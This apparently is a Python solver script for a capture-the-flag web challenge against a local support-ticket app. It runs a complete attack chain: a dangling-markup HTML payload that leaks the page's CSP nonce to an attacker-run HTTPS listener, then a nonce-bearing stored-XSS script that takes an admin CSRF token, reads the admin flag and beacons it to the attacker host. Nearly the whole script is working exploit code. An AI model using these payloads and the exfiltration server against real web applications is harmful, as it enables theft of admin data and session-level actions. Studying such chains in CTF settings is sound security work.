import os
import re
import ssl
import threading
import time
import uuid
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import unquote, urlparse

import requests

EXFIL = []
FLAG = []
CHANGED = threading.Event()
SOLVED = threading.Event()

BASE = 'http://127.0.0.1:61014'
ATTACKER_URL = 'https://host.docker.internal:8441'
SESSION = requests.Session()
USER = f'attacker-{uuid.uuid4().hex[:8]}'
EMAIL = f'{USER}@ztz0.com'
PASSWORD = 'Aa1!' + uuid.uuid4().hex[:12]

# Chromium fires a given <link rel=prerender> URL only once per
# browser session, so the flag beacon must differ between runs to not be deduped.
# GG THE PRERENDER SOLVER ONLY WORKS IN MY MACHINE
RUN_ID = uuid.uuid4().hex[:8]


class AttackerHandler(BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def do_GET(self):
        parts = urlparse(self.path).path.strip('/').split('/')
        if parts == ['exfil']:
            raw = urlparse(self.path).query.partition('d=')[2].split('&', 1)[0]
            data = unquote(raw)
            if data:
                EXFIL.append(data)
                CHANGED.set()

            self.send_response(204)
            self.send_header('Content-Length', '0')
            self.end_headers()
        elif parts == ['flag']:
            raw = urlparse(self.path).query.partition('flag=')[2].split('&', 1)[0]
            flag = unquote(raw)
            if flag:
                FLAG.append(flag)
                SOLVED.set()

            self.send_response(204)
            self.send_header('Content-Length', '0')
            self.end_headers()
        else:
            self.send_response(404)
            self.send_header('Content-Length', '0')
            self.end_headers()


d = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'cert')
key_p, cert_p = os.path.join(d, 'key.pem'), os.path.join(d, 'cert.pem')
httpd = ThreadingHTTPServer(('0.0.0.0', 8441), AttackerHandler)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain(cert_p, key_p)
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
threading.Thread(target=httpd.serve_forever, daemon=True).start()


PAYLOAD_PRE_ONE = (
    '<link rel=prerender href=#><img src=#><video src=#></video>'
    '<link rel=stylesheet href=#><link rel=preload href=# as=font>'
    '<iframe src=#></iframe><object data=#></object><link rel=manifest href=#>'
)
PAYLOAD_ONE = (
    f"<iframe srcdoc='{PAYLOAD_PRE_ONE}'></iframe><select><selectedcontent></selectedcontent>"
    f"<option selected><iframe srcdoc='{PAYLOAD_PRE_ONE}'></iframe><textarea></textarea>"
    f'<base/href="{ATTACKER_URL}/exfil?r=__RUN_ID__&d='
).replace('__RUN_ID__', str(RUN_ID))


response = SESSION.post(
    f'{BASE}/api/auth/register',
    json={'email': EMAIL, 'password': PASSWORD, 'name': USER},
    timeout=16,
)
response.raise_for_status()

response = SESSION.post(
    f'{BASE}/api/auth/login',
    json={'email': EMAIL, 'password': PASSWORD},
    timeout=16,
)
response.raise_for_status()
token = response.json()['accessToken']
headers = {'Authorization': f'Bearer {token}'}

ticket = SESSION.post(
    f'{BASE}/api/support',
    headers=headers,
    json={
        'title': 'ztzwashere',
        'description': PAYLOAD_ONE,
        'priority': 'LOW',
    },
    timeout=16,
)
ticket.raise_for_status()
first_ticket_id = ticket.json()['data']['id']

print(f'First ticket ID: {first_ticket_id}')

deadline = time.monotonic() + 240
nonce = None
while time.monotonic() < deadline and not nonce:
    for captured in EXFIL:
        match = re.search(r'<script nonce=["\']([^"\']+)', captured)
        if match:
            nonce = match.group(1)
            break

    if not nonce:
        CHANGED.wait(1)
        CHANGED.clear()

if not nonce:
    raise RuntimeError('No nonce captured')

print(f'Nonce: {nonce}')

payload_two = (
    """
<script nonce='__NONCE__'>
(async () => {
  const updated = await fetch("/api/admin/tickets/__TICKET_ID__/update", {
    method: "POST",
    credentials: "same-origin",
    headers: {
      "Content-Type": "application/json",
    },
    body: JSON.stringify({ status: "IN_REVIEW" }),
  });
  const data = await updated.json();
  const csrf = data._meta?.csrf;
  if (!csrf) {
    return;
  }

  const response = await fetch("/api/admin/stats", {
    credentials: "same-origin",
    headers: {
      "X-CSRF-Token": csrf,
    },
  });
  const stats = await response.json();
  const flag = stats.data?.flag;
  if (!flag) {
    return;
  }

  // const link = document.createElement("link");
  // link.rel = "prerender";
  // link.href = `__ATTACKER_URL__/flag?r=__RUN_ID__&flag=${encodeURIComponent(flag)}`;
  // document.head.append(link);
  new Image().src = `__ATTACKER_URL__/flag?r=__RUN_ID__&flag=${encodeURIComponent(flag)}`;
})();
</script>
""".replace('__NONCE__', nonce)
    .replace('__TICKET_ID__', str(first_ticket_id))
    .replace('__ATTACKER_URL__', ATTACKER_URL)
    .replace('__RUN_ID__', RUN_ID)
)

second = SESSION.post(
    f'{BASE}/api/support',
    headers=headers,
    json={
        'title': 'ztzwashere',
        'description': payload_two,
        'priority': 'LOW',
    },
    timeout=16,
)
second.raise_for_status()
ticket_id = second.json()['data']['id']

while time.monotonic() < deadline and not SOLVED.wait(1):
    pass

print(f'Flag: {FLAG[0]}')
